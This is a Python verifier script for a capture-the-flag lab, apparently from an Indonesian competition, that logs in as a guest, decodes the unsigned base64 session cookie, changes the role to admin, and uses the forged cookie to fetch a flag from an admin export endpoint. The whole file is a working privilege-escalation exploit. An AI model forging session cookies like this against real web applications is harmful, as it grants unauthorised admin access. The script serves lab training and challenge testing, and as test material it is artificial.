"""Exploit the unsigned session cookie to read the admin export."""

from __future__ import annotations

import base64
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def extract_flag() -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    body = urllib.parse.urlencode({"username": "guest", "password": "guest123"}).encode()
    opener.open(urllib.request.Request(f"{TARGET}/login", data=body, method="POST"), timeout=8).read()

    token = next((cookie.value for cookie in jar if cookie.name == "session"), None)
    if not token:
        raise ValueError("Cookie session tidak diterima setelah login.")

    padded = token + "=" * (-len(token) % 4)
    payload = json.loads(base64.urlsafe_b64decode(padded.encode()).decode())
    payload["role"] = "admin"
    forged = base64.urlsafe_b64encode(
        json.dumps(payload, separators=(",", ":")).encode()
    ).decode().rstrip("=")

    request = urllib.request.Request(
        f"{TARGET}/admin/export", headers={"Cookie": f"session={forged}"}
    )
    response = urllib.request.urlopen(request, timeout=8).read().decode("utf-8", "replace")
    match = re.search(r"LKS\{[^}]+\}", response)
    if not match:
        raise ValueError("Flag tidak ditemukan pada respons admin export.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
